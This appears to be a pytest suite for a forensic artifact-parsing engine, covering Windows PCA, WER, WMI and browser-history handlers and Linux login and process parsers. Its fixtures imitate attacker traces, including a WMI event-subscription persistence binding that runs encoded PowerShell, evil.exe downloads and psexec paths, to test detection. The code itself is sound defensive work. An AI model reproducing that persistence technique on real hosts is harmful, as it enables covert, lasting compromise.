    from artifact_engine.handlers import win_eventlogs_hayabusa as haya

    _hayabusa_install(tmp_path, monkeypatch, _HAYABUSA_HELP_3,
                      says={"csv-timeline": "[ERROR] The rules were not found.\n"})

    with pytest.raises(RuntimeError, match=r"csv-timeline exit 0 \(\[ERROR\]"):
        haya.run(_ctx(tmp_path, tmp_path / "CSVs"))


def test_handler_hayabusa_an_error_line_beside_a_finished_view_is_not_a_failure(tmp_path,
                                                                                monkeypatch):
    """A scan that wrote its timeline may still complain about one log."""
    from artifact_engine.handlers import win_eventlogs_hayabusa as haya

    _hayabusa_install(tmp_path, monkeypatch, _HAYABUSA_HELP_4, writes=("dfir-timeline",),
                      says={"dfir-timeline": "[ERROR] one log could not be parsed.\n"})

    haya.run(_ctx(tmp_path, tmp_path / "CSVs"))

    assert (tmp_path / "CSVs" / "alert_hayabusa_timeline.csv").is_file()


def test_handler_hayabusa_runs_from_an_absolute_folder_with_a_relative_tools_dir(tmp_path,
                                                                                 monkeypatch):
    """MEASURED: a relative tools dir handed hayabusa `-r`/`-c` paths relative to the
    folder it was started in -- "[ERROR] ... not found" and an empty timeline."""
    from artifact_engine.handlers import win_eventlogs_hayabusa as haya

    _hayabusa_install(tmp_path, monkeypatch, _HAYABUSA_HELP_4)
    scripted = haya.procs.run
    cwds: list[str] = []
    monkeypatch.setattr(haya.procs, "run",
                        lambda argv, **kw: cwds.append(kw.get("cwd")) or scripted(argv, **kw))
    monkeypatch.chdir(tmp_path)

    haya.run(_ctx(Path("."), Path("CSVs")))

    assert cwds and all(Path(c).is_absolute() for c in cwds)


def test_docs_parser_and_profile_counts_are_current():
    """README and ARCHITECTURE advertise how many parsers/profiles ship. Those
    numbers drifted three releases behind (92 vs 95) because nothing checked them,
    and a stale count in the README is the first thing a reader distrusts. Pin them
    to the manifests so adding a parser fails here until the docs follow."""
    import re as _re

    from artifact_engine.config import Config
    from artifact_engine.registry import load_parsers, load_profiles

    parsers = load_parsers(Config().parser_dirs)
    total = len(parsers)
    win = sum(1 for p in parsers if p.os == "windows")
    lin = sum(1 for p in parsers if p.os == "linux")
    profiles = len(load_profiles(Config().profile_dirs))
    repo = Path(__file__).resolve().parent.parent

    # The count of parsers that WRITE the flag, which ARCHITECTURE states in prose.
    # It has gone stale twice (once by ten) because nothing measured it, and a
    # wrong number there is read as a statement about coverage.
    #
    # Measured over the HANDLERS, and through the shared helpers: counting every
    # file under handlers/ that holds the literal counted `_ransom.py`, which is
    # not a handler, and missed the two that take their header from it and never
    # name the column -- two errors one apart, which let the number drift while
    # this test watched it (v0.7.85).
    pkg = repo / "src" / "artifact_engine"
    # A helper counts when it WRITES the column -- `"suspicious"` closing a header
    # list, as `_ransom.columns()` does -- not when it only reads one, as
    # a table-reading helper does to rank other tables' rows (v0.7.99).
    helpers = [f.stem for f in sorted(pkg.glob("handlers/_*.py"))
               if _re.search(r'"suspicious"\s*\]', f.read_text(encoding="utf-8"))]
    writers = 0
    for f in sorted(pkg.glob("handlers/*.py")):
        if not f.name.startswith(("win_", "lin_")):
            continue
        src = f.read_text(encoding="utf-8")
        # a writer names the column in its header list (`"suspicious"]` or `,`); a
        # handler that only reads another table's flag (win_sigma) does not write one
        if _re.search(r'"suspicious"\s*[\],]', src) or any(h in src for h in helpers):
            writers += 1
    arch_text = (repo / "docs" / "ARCHITECTURE.md").read_text(encoding="utf-8")
    words = {28: "Twenty-eight", 29: "Twenty-nine", 30: "Thirty", 31: "Thirty-one",
             32: "Thirty-two", 33: "Thirty-three", 34: "Thirty-four",
             35: "Thirty-five", 36: "Thirty-six", 37: "Thirty-seven",
             38: "Thirty-eight", 39: "Thirty-nine", 40: "Forty",
             41: "Forty-one", 42: "Forty-two", 43: "Forty-three",
             44: "Forty-four", 45: "Forty-five"}
    spelled = words.get(writers, str(writers))
    assert f"{spelled} handlers (plus `core/lateral.py`) carry a `suspicious` column"         in arch_text, (f"ARCHITECTURE says a stale number of `suspicious` writers; "
                       f"measured {writers} ({spelled})")
    # The same figure opens core/findings.py, which is the module that reads the
    # column: two copies of one number, so both are checked against the measure.
    findings_doc = (pkg / "core" / "findings.py").read_text(encoding="utf-8")
    assert f"{spelled} of the " in findings_doc, (
        f"core/findings.py says a stale number of `suspicious` writers; "
        f"measured {writers} ({spelled})")

    readme = (repo / "README.md").read_text(encoding="utf-8")
    assert f"forensic%20parsers-{total}-" in readme, "README badge count is stale"
    # the prose may wrap, so match across whitespace rather than a fixed line
    assert _re.search(rf"\*\*{total}\s+forensic\s+parsers\*\*", readme), \
        "README prose count is stale"

    arch = (repo / "docs" / "ARCHITECTURE.md").read_text(encoding="utf-8")
    m = _re.search(r"\*\*Current state\*\*: (\d+) parsers \((\d+) Windows / (\d+) Linux\), "
                   r"(\d+) detection profiles", arch)
    assert m, "ARCHITECTURE '**Current state**' line no longer parses"
    assert [int(x) for x in m.groups()] == [total, win, lin, profiles], \
        f"ARCHITECTURE counts stale: {m.groups()} vs {(total, win, lin, profiles)}"


def test_every_dependency_declares_an_upper_bound():
    """An open-ended requirement lets whoever installs next pick the version, and
    the way that fails here is silent: `pysigma-backend-sqlite` 2.0.0 changed what
    the generated SQL names, so on a fresh install every Sigma rule read a table no
    case has -- the queries ran, matched nothing, and the run reported no detection
    at all (v0.7.76). An empty findings table reads exactly like a clean host, so
    nothing downstream of it can catch this. A cap cannot stop a minor release from
    doing the same, but it stops a MAJOR one, which is where it has happened.

    `build-system.requires` is out of scope on purpose: a broken build backend
    fails at install time, loudly, which is the opposite failure.
    """
    import re as _re

    repo = Path(__file__).resolve().parent.parent
    text = (repo / "pyproject.toml").read_text(encoding="utf-8")
    # comments may hold anything, including quotes -- read the arrays without them
    body = "\n".join(ln for ln in text.splitlines() if not ln.lstrip().startswith("#"))

    reqs = []
    for head in (r"^dependencies = \[", r"^dev = \["):
        m = _re.search(head, body, _re.MULTILINE)
        assert m, f"pyproject no longer has a {head!r} array"
        reqs += _re.findall(r'"([^"]+)"', body[m.end():body.index("]", m.end())])

    assert len(reqs) >= 14, f"only found {len(reqs)} requirements -- the arrays moved"
    unbounded = [r for r in reqs if "<" not in r and "==" not in r]
    assert not unbounded, ("these requirements let a new MAJOR in unseen: "
                           + ", ".join(unbounded))


def test_every_date_column_declares_its_basis_in_the_docs():
    """ARCHITECTURE §5 claims a full sweep found every date-bearing CSV column and
    labels each `_utc` / `_local` / deliberately-unsuffixed. That claim went stale
    (`sudo_log.time_local`, `fortigate.time_local`, `cron_log.timestamp` and the
    aggregate web `first_seen`/`last_seen` were all missing), and an analyst who
    trusts an unlisted column's zone reads the hours wrong. Re-run the sweep here so
    a new parser's timestamp cannot ship undocumented."""
    import re as _re

    repo = Path(__file__).resolve().parent.parent
    handlers = repo / "src" / "artifact_engine" / "handlers"
    arch = (repo / "docs" / "ARCHITECTURE.md").read_text(encoding="utf-8")
    # the doc groups siblings as `bodyfile.{atime,mtime}_utc`: expand before matching
    for brace in _re.finditer(r"\{([a-z0-9_,]+)\}([a-z0-9_]*)", arch):
        arch += "".join(f" {part}{brace.group(2)}" for part in brace.group(1).split(","))

    datey = _re.compile(
        r'"([a-z0-9_]*(?:time|date|seen|stamp|visit|modif|creat|instal|latest)[a-z0-9_]*)"')
    # names that read as dates but are not: a duration, a service, a registry value
    not_a_date = {"timeout", "timezone", "datetime", "update", "endpoint", "timer",
                  "time_provider", "visit_count", "eventtime", "installed_by",
                  # Hindsight: a visit's ids, how it came and how long it lasted
                  "visit_id", "from_visit", "opener_visit", "visit_source", "visit_duration",
                  "seen_in",               # _intel: the tables a value is in
                  "runtime",               # the container runtime: docker, podman
                  "last_visited", "uninstall",   # art_reg_file_dialogs kind; the uninstall command
                  "install_location", "install_source",   # art_reg_installed: a folder, a path
                  # registry value names win_grouppolicy matches on (v0.7.136)
                  "disablerealtimemonitoring", "processcreationincludecmdline_enabled"}

    found: set[str] = set()
    for f in sorted(handlers.glob("*.py")):
        src = f.read_text(encoding="utf-8")
        for blk in _re.finditer(r"\[((?:[^\[\]]|\n)*?)\]", src):
            body = blk.group(1)
            if body.count('"') < 4:        # not a header list
                continue
            found |= {c for c in datey.findall(body) if c not in not_a_date}

    missing = sorted(c for c in found if c not in arch)
    assert not missing, (
        f"date column(s) not declared in ARCHITECTURE §5: {missing} - add each to the "
        "_utc / _local / no-suffix list, or to not_a_date here if it is not a date")


def test_bundled_parsers_load():
    """Every bundled manifest validates (catches a broken new YAML)."""
    import yaml as _yaml

    from artifact_engine.config import DATA_DIR, Config
    from artifact_engine.registry import load_parsers

    ids = {p.id for p in load_parsers(Config().parser_dirs)}
    assert {
        "art_wmi_persistence", "art_wmi_ccm_rua", "art_pca", "art_wer",
        "art_search_index", "art_lnk", "art_jumplist", "art_recyclebin", "art_sum",
        "art_recentfilecache", "art_usn", "art_win_timeline",
        "art_shell_history", "art_users", "art_tasks_linux", "art_authorized_keys",  # linux
        "art_process_network", "art_logins", "art_machine_info_linux",
        "alert_file_anomalies",  # linux live-response
        "art_log_auth", "art_packages", "art_executable_hashes", "art_bodyfile",  # linux wave 2
        "alert_log_sigma",  # linux sigma detections
    } <= ids
    # renamed in v0.7.158 so the id is the table: the old ids are gone, and each
    # is retired by its successor, or its last table stays in every parsed case
    renamed = {"bash", "cron", "ssh", "network", "machineinfo", "anomalies", "auth",
               "hashes", "sigma", "huntweb", "kernel", "proc_anomalies",
               "proc_identity", "netconfig",
               "cron_jobs"}                  # v0.7.168: folded into tasks
    assert not renamed & ids
    replaced = {old: names for p in load_parsers(Config().parser_dirs)
                for old, names in p.replaces.items()}
    # or, when the successor was removed too, the old id is retired on its own
    from artifact_engine.core import retired
    gone = set(retired.load())
    assert renamed - gone <= set(replaced) and all(replaced[o] for o in renamed - gone)
    assert {"network", "processes", "network_connections"} <= gone

    # Every bundled yaml must become a loaded parser. Two ways a manifest is
    # silently dropped, both of which once hid the Windows `yara` behind the
    # Linux one: a duplicate id (load_parsers dedups by id) OR a duplicate
    # FILENAME (the override mechanism dedups by basename across the rglob, so
    # windows/x.yaml and linux/x.yaml collide even with distinct ids).
    files = list((DATA_DIR / "parsers").rglob("*.yaml"))
    names = [f.name for f in files]
    dup_names = sorted({n for n in names if names.count(n) > 1})
    assert not dup_names, f"parser filename collision across OS folders: {dup_names}"
    file_ids = [_yaml.safe_load(f.read_text(encoding="utf-8"))["id"] for f in files]
    dup_ids = sorted({i for i in file_ids if file_ids.count(i) > 1})
    assert not dup_ids, f"duplicate parser id(s) across OS folders: {dup_ids}"
    assert len(load_parsers(Config().parser_dirs)) == len(files)


def test_handler_pca(tmp_path):
    from artifact_engine.handlers import win_pca
    pca = tmp_path / "Windows" / "appcompat" / "pca"
    pca.mkdir(parents=True)
    (pca / "PcaAppLaunchDic.txt").write_text(
        "C:\\Users\\bob\\evil.exe|2023-09-21 13:25:30.123\n"
        "\\\\SHARE\\tools\\psexec.exe|2023-09-21 14:00:00.000\n",
        encoding="utf-16",
    )
    out = tmp_path / "CSVs"
    win_pca.run(_ctx(tmp_path, out))
    text = (out / "art_pca.csv").read_text(encoding="utf-8")
    # PCA writes the host's LOCAL time with no offset in the string, and it is a
    # verbatim passthrough -> the header must say `_local`, never bare or `_utc`
    assert text.splitlines()[0] == "path,last_executed_local"
    assert "evil.exe,2023-09-21 13:25:30.123" in text
    assert "\\\\SHARE\\tools\\psexec.exe" in text


def test_handler_pca_general(tmp_path, caplog):
    """PcaGeneralDb0/1: eight pipe-delimited fields per run (the community's order);
    a line that does not split into eight is kept whole, never forced into columns."""
    import csv as _csv

    from artifact_engine.handlers import win_pca
    pca = tmp_path / "Windows" / "appcompat" / "pca"
    pca.mkdir(parents=True)
    (pca / "PcaGeneralDb0.txt").write_text(
        "2026-01-05 10:00:00.123|2|%USERPROFILE%\\\\Downloads\\\\tunnelx.exe|TunnelX|Example Ltd|"
        "2.1|0006abcd|Abnormal process exit with code 0x80\n"
        "not|a|record\n", encoding="utf-16")
    (pca / "PcaGeneralDb1.txt").write_text(
        "2026-01-06 11:00:00.000|1|C:\\Tools\\x.exe|X|Y|1.0|0007|0\n", encoding="utf-16")
    out = tmp_path / "CSVs"
    with caplog.at_level("WARNING", logger="aeng.test"):
        win_pca.run_general(_ctx(tmp_path, out))
    with open(out / "art_pca_general.csv", encoding="utf-8", newline="") as fh:
        rows = list(_csv.DictReader(fh))

    assert rows[0] == {"timestamp_local": "2026-01-05 10:00:00.123", "run_status": "2",
                       "path": "%USERPROFILE%\\Downloads\\tunnelx.exe",
                       "description": "TunnelX", "vendor": "Example Ltd", "version": "2.1",
                       "program_id": "0006abcd",
                       "exit_code": "Abnormal process exit with code 0x80", "extra": "",
                       "source_file": "PcaGeneralDb0.txt"}
    assert (rows[1]["path"], rows[1]["extra"]) == ("", "not|a|record")
    assert rows[2]["source_file"] == "PcaGeneralDb1.txt"
    assert "1 line(s) without the 8 expected fields" in caplog.text

    from artifact_engine.handlers import _execution as X
    (out / "art_pca_general.csv").replace(out / "x.csv")
    (out / "Execution").mkdir()
    (out / "x.csv").replace(out / "Execution" / "art_pca_general.csv")
    assert [s.name for s in X.pca(out)] == ["tunnelx.exe", "x.exe"]


def test_handler_wer(tmp_path):
    from artifact_engine.handlers import win_wer
    rep = tmp_path / "ProgramData" / "Microsoft" / "Windows" / "WER" / "ReportArchive" / "Crit_1"
    rep.mkdir(parents=True)
    (rep / "Report.wer").write_text(
        "Version=1\n"
        "EventType=APPCRASH\n"
        "EventTime=133401600000000000\n"
        "AppPath=C:\\Windows\\System32\\evil.exe\n"
        "Sig[0].Name=Application Name\nSig[0].Value=evil.exe\n"
        "Sig[6].Name=Fault Module Name\nSig[6].Value=ntdll.dll\n",
        encoding="utf-16",
    )
    out = tmp_path / "CSVs"
    win_wer.run(_ctx(tmp_path, out))
    text = (out / "art_wer.csv").read_text(encoding="utf-8")
    # FILETIME's epoch is 1601 UTC, so the rendered value is UTC -> `_utc` header
    assert text.splitlines()[0].startswith("report,event_type,timestamp_utc,")
    assert "APPCRASH" in text
    assert "C:\\Windows\\System32\\evil.exe" in text
    assert "ntdll.dll" in text
    assert ",2023-09-26 00:00:00," in text  # EventTime FILETIME -> UTC date-time


def test_handler_wmi_persistence(tmp_path):
    from artifact_engine.handlers import win_wmi
    repo = tmp_path / "Windows" / "System32" / "wbem" / "Repository"
    repo.mkdir(parents=True)
    blob = (
        b"\x00" * 32
        + b'_FilterToConsumerBinding.Consumer="CommandLineEventConsumer.Name=\"Evil\"" '
        + b'Filter="__EventFilter.Name=\"EvilFlt\""'
        + b"\x00" * 64
        + b"CommandLineEventConsumer\x00\x00powershell.exe -enc QQBBQQ==\x00\x00Evil\x00\x00"
        + b"EvilFlt\x00\x00SELECT * FROM __InstanceModificationEvent WITHIN 60\x00\x00"
    )
    (repo / "OBJECTS.DATA").write_bytes(blob)
    out = tmp_path / "CSVs"
    win_wmi.persistence(_ctx(tmp_path, out))
    text = (out / "art_wmi_persistence.csv").read_text(encoding="utf-8")
    assert "Evil-EvilFlt" in text
    assert "CommandLineEventConsumer" in text
    assert "powershell.exe -enc QQBBQQ==" in text
    assert "SELECT * FROM __InstanceModificationEvent WITHIN 60" in text


def test_handler_wmi_ccm_rua_xml(tmp_path):
    from artifact_engine.handlers import win_wmi
    repo = tmp_path / "Windows" / "System32" / "wbem" / "Repository"
    repo.mkdir(parents=True)
    blob = (
        b"junk......"
        b"<CCM_RecentlyUsedApps>"
        b"<CompanyName>Evil Corp</CompanyName>"
        b"<ExplorerFileName>evil.exe</ExplorerFileName>"
        b"<FolderPath>C:\\Temp</FolderPath>"
        b"<LastUsedTime>20230921132530.000000+000</LastUsedTime>"
        b"<LastUserName>DOMAIN\\admin</LastUserName>"
        b"</CCM_RecentlyUsedApps>"
    )
    (repo / "OBJECTS.DATA").write_bytes(blob)
    out = tmp_path / "CSVs"
    win_wmi.ccm_rua(_ctx(tmp_path, out))
    text = (out / "art_wmi_ccm_rua.csv").read_text(encoding="utf-8")
    head = text.splitlines()[0]
    assert "last_used_time_utc" in head and "timestamp1_utc,timestamp2_utc" in head
    assert "evil.exe" in text
    assert "2023-09-21 13:25:30" in text     # already UTC (+000) -> unchanged
    assert "DOMAIN\\admin" in text


def test_wmi_cim_datetime_offset_is_applied_not_dropped(tmp_path):
    """CCM's LastUsedTime is a CIM_DATETIME whose trailing `sUUU` is the record's
    offset from UTC IN MINUTES. Truncating at the seconds (the old behaviour) kept
    the local wall-clock while the column claims UTC -- a silent 2 h error on a
    Madrid client. The offset is applied instead, so `+120` moves BACK to UTC."""
    from artifact_engine.handlers.win_wmi import _wmi_used_time

    assert _wmi_used_time("20230921132530.000000+000") == "2023-09-21 13:25:30"  # already UTC
    assert _wmi_used_time("20230921132530.000000+120") == "2023-09-21 11:25:30"  # UTC+2 -> UTC
    assert _wmi_used_time("20230921132530.000000-300") == "2023-09-21 18:25:30"  # UTC-5 -> UTC
    # no parseable offset -> digits kept as-is rather than guessed at
    assert _wmi_used_time("20230921132530") == "2023-09-21 13:25:30"
    assert _wmi_used_time("not-a-time") == "not-a-time"


def _concurrent_probe(ctx):
    """Test handler: writes its own output into ctx.out AND drops a 'foreign' file
    into the shared category dir (ctx.out.parent), as if another parser wrote there
    concurrently. Used to prove `short` only renames this parser's own files."""
    ctx.out.mkdir(parents=True, exist_ok=True)
    (ctx.out / "NetworkUsages.csv").write_text("a\n", encoding="utf-8")
    (ctx.out.parent / "art_wmi_ccm_rua.csv").write_text("foreign\n", encoding="utf-8")


def test_short_isolation_no_cross_rename(tmp_path):
    out = tmp_path / "CSVs"
    out.mkdir()
    p = ParserManifest(id="srumlike", handler=f"{__name__}:_concurrent_probe", short="art_srum")
    r = run_parser(p, _ctx(tmp_path, out))
    assert r.status == "ok"
    names = {f.name for f in out.glob("*.csv")}
    assert "art_srum_network_usages.csv" in names      # own output gets the short prefix
    assert "art_wmi_ccm_rua.csv" in names              # foreign output left untouched
    assert "art_srum_art_wmi_ccm_rua.csv" not in names  # the concurrency bug must not recur
    assert not (out / ".work_srumlike").exists()   # private work dir cleaned up


def test_consolidate_keeps_oversized_int_table(tmp_path):
    import sqlite3

    (tmp_path / "CSVs").mkdir()
    # 1e19 is > int64 max but fits uint64 -> pandas reads the column as uint64
    # (not object), reproducing the real Amcache overflow that the str retry fixes.
    big = "10000000000000000000"
    (tmp_path / "CSVs" / "amc.csv").write_text(
        f"name,id\nfoo,{big}\nbar,{big}\n", encoding="utf-8"
    )
    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])
    consolidate.build(m)

    db = tmp_path / "host.db"
    assert db.is_file()
    con = sqlite3.connect(db)
    try:
        n = con.execute("SELECT count(*) FROM amc").fetchone()[0]
        val = con.execute("SELECT id FROM amc LIMIT 1").fetchone()[0]
    finally:
        con.close()
    assert n == 2  # full table kept (oversized int coerced to text), not dropped/partial
    assert str(val) == big  # value preserved exactly as text


def test_handler_browser_chromium(tmp_path):
    import sqlite3

    from artifact_engine.handlers import win_browser

    prof = (tmp_path / "Users" / "alice" / "AppData" / "Local" / "Google"
            / "Chrome" / "User Data" / "Default")
    prof.mkdir(parents=True)
    con = sqlite3.connect(prof / "History")
    con.execute("CREATE TABLE urls (id INTEGER, url TEXT, title TEXT, "
                "visit_count INTEGER, last_visit_time INTEGER)")
    con.execute("INSERT INTO urls VALUES (1,'http://evil.test','Evil Site',3,13350000000000000)")
    con.execute("CREATE TABLE downloads (id INTEGER, target_path TEXT, tab_url TEXT, "
                "total_bytes INTEGER, start_time INTEGER, end_time INTEGER)")
    con.execute("INSERT INTO downloads VALUES "
                "(1,'C:\\Users\\alice\\Downloads\\evil.exe','http://evil.test/evil.exe',"
                "1024,13350000000000000,13350000000000000)")
    con.commit()
    con.close()

    out = tmp_path / "CSVs"
    win_browser.run(_ctx(tmp_path, out))

    hist = (out / "art_browser_history.csv").read_text(encoding="utf-8")
    # timestamp columns are labelled _utc in the header (values are pure UTC, no
    # local offset) so an analyst never mistakes them for local time
    assert hist.splitlines()[0] == \
        "user,browser,profile,url,title,visit_count,last_visit_utc"
    # 13350000000000000 us since the 1601 WebKit epoch = 2024-01-17 21:20:00 UTC
    assert "alice,Chrome,Default,http://evil.test,Evil Site,3,2024-01-17 21:20:00" in hist
    dl = (out / "art_browser_downloads.csv").read_text(encoding="utf-8")
    assert dl.splitlines()[0] == \
        "user,browser,profile,path,source_url,bytes,start_utc,end_utc"
    assert "evil.exe" in dl and "http://evil.test/evil.exe" in dl
    assert "2024-01-17 21:20:00,2024-01-17 21:20:00" in dl    # UTC, not UTC+2


# --------------------------------------------------------------------------- #
# Linux live-response handlers (UAC)
# --------------------------------------------------------------------------- #
def _lr(tmp_path: Path) -> Path:
    d = tmp_path / "live_response"
    (d / "network").mkdir(parents=True)
    (d / "system").mkdir(parents=True)
    (d / "process").mkdir(parents=True)
    return d


def test_handler_logins_last_and_failed(tmp_path):
    from artifact_engine.handlers import lin_logins
    lr = _lr(tmp_path)
    (lr / "system" / "last.txt").write_text(
        "root     pts/0        10.0.0.9    Tue May 26 16:07   still logged in\n"
        "root     pts/1        10.0.0.9    Tue May 26 12:46 - 12:51  (00:05)\n"
        "\nwtmp begins Mon May  1 00:00:00 2026\n",
        encoding="utf-8",
    )
    (lr / "system" / "lastb.txt").write_text(
        "admin    ssh:notty    8.8.8.8     Wed May 20 09:42 - 09:42  (00:00)\n",
        encoding="utf-8",
    )
    (lr / "system" / "lastlog.txt").write_text(
        "Username         Port     From             Latest\n"
        "root             pts/0    10.0.0.9         Tue May 26 16:07:11 +0200 2026\n"
        "daemon                                     **Never logged in**\n",
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_logins.run(_ctx(tmp_path, out))
    text = (out / "art_logins.csv").read_text(encoding="utf-8")
    # no wtmp/btmp binary: the text renderings are the record
    assert ",Tue May 26 16:07,still logged in,ok,,root,pts/0,10.0.0.9,last," in text
    assert ",Tue May 26 12:46,12:51  (00:05),ok,,root,pts/1,10.0.0.9,last," in text  # "- " gone
    assert ",Wed May 20 09:42,09:42  (00:00),failed,,admin,ssh:notty,8.8.8.8,lastb," in text
    assert "wtmp begins" not in text   # footer dropped
    # lastlog joins the same table: the latest login per account
    assert (",Tue May 26 16:07:11 +0200 2026,,ok,LASTLOG,root,pts/0,10.0.0.9,lastlog,"
            in text)
    assert "daemon" not in text and not (out / "lastlog.csv").exists()


def test_lastlog_blank_columns_do_not_shift_the_date():
    """A console login has no `From`, a login without a terminal no `Port`:
    splitting on whitespace put the date's weekday into the host. A user name
    longer than its 16 columns (an AD account) pushes the rest right."""
    from artifact_engine.handlers.lin_logins import _parse_lastlog

    def ll(user, port, frm, date):            # lastlog's own `%-16s %-8.8s %-16s %s`
        return f"{user:<16} {port:<8.8} {frm:<16} {date}"

    ad = "jdoe.longname@corp.example.local"
    lines = [
        ll("Username", "Port", "From", "Latest"),
        ll("root", "pts/0", "10.0.0.9", "Tue May 26 16:07:11 +0200 2026"),
        ll("jdoe", "tty1", "", "Wed May 20 09:00:00 +0200 2026"),
        ll("svc", "", "10.0.0.5", "Thu May 21 10:00:00 +0200 2026"),
        ll(ad, "pts/2", "10.0.0.7", "Fri May 22 11:00:00 +0200 2026"),
        ll(ad, "tty2", "", "Sat May 23 12:00:00 +0200 2026"),
        ll("olduser", "pts/3", "10.0.0.8", "26-May-2026"),
    ]
    assert list(_parse_lastlog(lines)) == [
        ("root", "pts/0", "10.0.0.9", "Tue May 26 16:07:11 +0200 2026"),
        ("jdoe", "tty1", "", "Wed May 20 09:00:00 +0200 2026"),
        ("svc", "", "10.0.0.5", "Thu May 21 10:00:00 +0200 2026"),
        (ad, "pts/2", "10.0.0.7", "Fri May 22 11:00:00 +0200 2026"),
        (ad, "tty2", "", "Sat May 23 12:00:00 +0200 2026"),
        ("olduser", "pts/3", "10.0.0.8", "26-May-2026"),   # unknown form: as before
    ]


def test_handler_logins_text_rows_get_utc_from_the_zone_and_the_weekday(tmp_path):
    """`last` prints a local time with no year. With the host's zone and the
    acquisition's date the year is the latest whose date has that weekday --
    wtmp spans years, so `Fri May 26` is 2023, not the year before the
    acquisition."""
    import csv

    from artifact_engine.handlers import lin_logins
    lr = _lr(tmp_path)
    (lr / "system" / "last.txt").write_text(
        "root     pts/0        10.0.0.9    Tue May 26 16:07   still logged in\n"
        "jdoe     pts/1        10.0.0.9    Fri May 26 12:46 - 12:51  (00:05)\n",
        encoding="utf-8")
    (lr / "system" / "lastlog.txt").write_text(
        "Username         Port     From             Latest\n"
        "root             pts/0    10.0.0.9         Tue May 26 16:07:11 +0200 2026\n",
        encoding="utf-8")
    out = tmp_path / "CSVs"

    def utc():
        lin_logins.run(_ctx(tmp_path, out))
        with open(out / "art_logins.csv", encoding="utf-8", newline="") as fh:
            return [(r["source"], r["user"], r["timestamp_utc"]) for r in csv.DictReader(fh)]

    # no zone: the yearless text stays local only; lastlog carries its own offset
    assert utc() == [("last", "root", ""), ("last", "jdoe", ""),
                     ("lastlog", "root", "2026-05-26 14:07:11")]
    (tmp_path / "[root]" / "etc").mkdir(parents=True)
    (tmp_path / "[root]" / "etc" / "timezone").write_text("Europe/Madrid\n", encoding="utf-8")
    (tmp_path / "uac.log").write_text("2026-06-20 12:00:00 +0200 INFO UAC started\n",
                                      encoding="utf-8")
    assert utc() == [("last", "root", "2026-05-26 14:07:00"),
                     ("last", "jdoe", "2023-05-26 10:46:00"),
                     ("lastlog", "root", "2026-05-26 14:07:11")]


def test_handler_logins_text_only_where_the_binary_gave_nothing(tmp_path):
    """`last` is wtmp rendered again, truncated: with the binary it adds nothing.
    Each text stands in only for its own file -- lastb with no btmp, here."""
    import csv

    from artifact_engine.handlers import lin_logins
    lr = _lr(tmp_path)
    (lr / "system" / "last.txt").write_text(
        "root     pts/0        10.0.0.9    Tue May 26 16:07   still logged in\n",
        encoding="utf-8")
    (lr / "system" / "lastb.txt").write_text(
        "admin    ssh:notty    8.8.8.8     Wed May 20 09:42 - 09:42  (00:00)\n",
        encoding="utf-8")
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    (log / "wtmp").write_bytes(_utmp_record(7, "pts/0", "root", "10.0.0.9", 1700000000)
                               + _utmp_record(2, "~", "reboot", "", 1699990000))
    out = tmp_path / "CSVs"
    lin_logins.run(_ctx(tmp_path, out))
    with open(out / "art_logins.csv", encoding="utf-8", newline="") as fh:
        rows = [(r["source"], r["result"], r["type"], r["user"]) for r in csv.DictReader(fh)]
    assert rows == [("wtmp", "ok", "USER_PROCESS", "root"), ("wtmp", "", "BOOT_TIME", "reboot"),
                    ("lastb", "failed", "", "admin")]


def test_handler_logins_nothing_to_read_is_a_skip(tmp_path):
    import pytest

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import lin_logins
    with pytest.raises(HandlerSkip):
        lin_logins.run(_ctx(tmp_path, tmp_path / "CSVs"))


def test_handler_process_network_netstat_without_ss_and_ps_lstart(tmp_path):
    """Without ss the sockets come from netstat; `ps` gives user, start and command."""
    from artifact_engine.handlers import lin_process_network
    lr = _lr(tmp_path)
    (lr / "network" / "netstat_-anp.txt").write_text(
        "Proto Recv-Q Send-Q Local Address  Foreign Address  State   PID/Program name\n"
        "tcp        0      0 127.0.0.1:3306 0.0.0.0:*        LISTEN  1557/mariadbd\n"
        "udp        0      0 0.0.0.0:68     0.0.0.0:*                -\n",
        encoding="utf-8",
    )
    (lr / "process" / "ps_-axo_pid_user_lstart_args.txt").write_text(
        "    PID USER     STARTED COMMAND\n"
        "      1 root     Fri May 22 15:20:16 2026 /sbin/init\n"
        "   1557 mysql    Fri May 22 15:21:00 2026 /usr/sbin/mariadbd --basedir=/usr\n",
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_process_network.run(_ctx(tmp_path, out))
    import csv
    with open(out / "art_process_network.csv", encoding="utf-8", newline="") as fh:
        rows = list(csv.DictReader(fh))
    by = {(r["pid"], r["proto"]): r for r in rows}
    db = by[("1557", "tcp")]
    assert (db["user"], db["start_local"], db["command_line"], db["state"], db["local_port"],
            db["source"]) == ("mysql", "2026-05-22 15:21:00",
                              "/usr/sbin/mariadbd --basedir=/usr", "LISTEN", "3306", "uac/netstat")
    assert by[("", "udp")]["local_port"] == "68"            # a socket with no owner is kept
    assert by[("1", "")]["command_line"] == "/sbin/init"          # init holds no socket: its own row
    assert "PID" not in {r["pid"] for r in rows}             # the ps header is skipped


def test_handler_machineinfo_hostnamectl_and_nis(tmp_path):
    import json

    from artifact_engine.handlers import lin_machineinfo
    lr = _lr(tmp_path)
    (lr / "network" / "hostnamectl.txt").write_text(
        " Static hostname: web01\n"
        "Operating System: Ubuntu 24.04.4 LTS\n"
        "          Kernel: Linux 6.8.0-117-generic\n"
        "      Machine ID: abc123\n",
        encoding="utf-8",
    )
    (lr / "network" / "ip_addr_show.txt").write_text(
        "    inet 127.0.0.1/8 scope host lo\n"
        "    inet 203.0.113.204/24 scope global eth0\n"
        "    inet6 fe80::250:56ff:fea4:ef95/64 scope link\n",
        encoding="utf-8",
    )
    (tmp_path / "[root]" / "etc").mkdir(parents=True)
    (tmp_path / "[root]" / "etc" / "passwd").write_text(
        "root:x:0:0:root:/root:/bin/bash\n"
        "nobody:x:65534:65534:nobody:/:/usr/sbin/nologin\n"
        "+::::::\n",   # NIS entry must be ignored
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_machineinfo.run(_ctx(tmp_path, out))
    info = json.loads((out / "art_machine_info.json").read_text(encoding="utf-8"))
    assert info["machine_name"] == "web01"
    assert info["product_name"] == "Ubuntu 24.04.4 LTS"
    assert info["IPs"] == ["203.0.113.204"]          # loopback + link-local dropped
    assert info["users"] == ["root"]                  # nobody (nologin) + NIS dropped


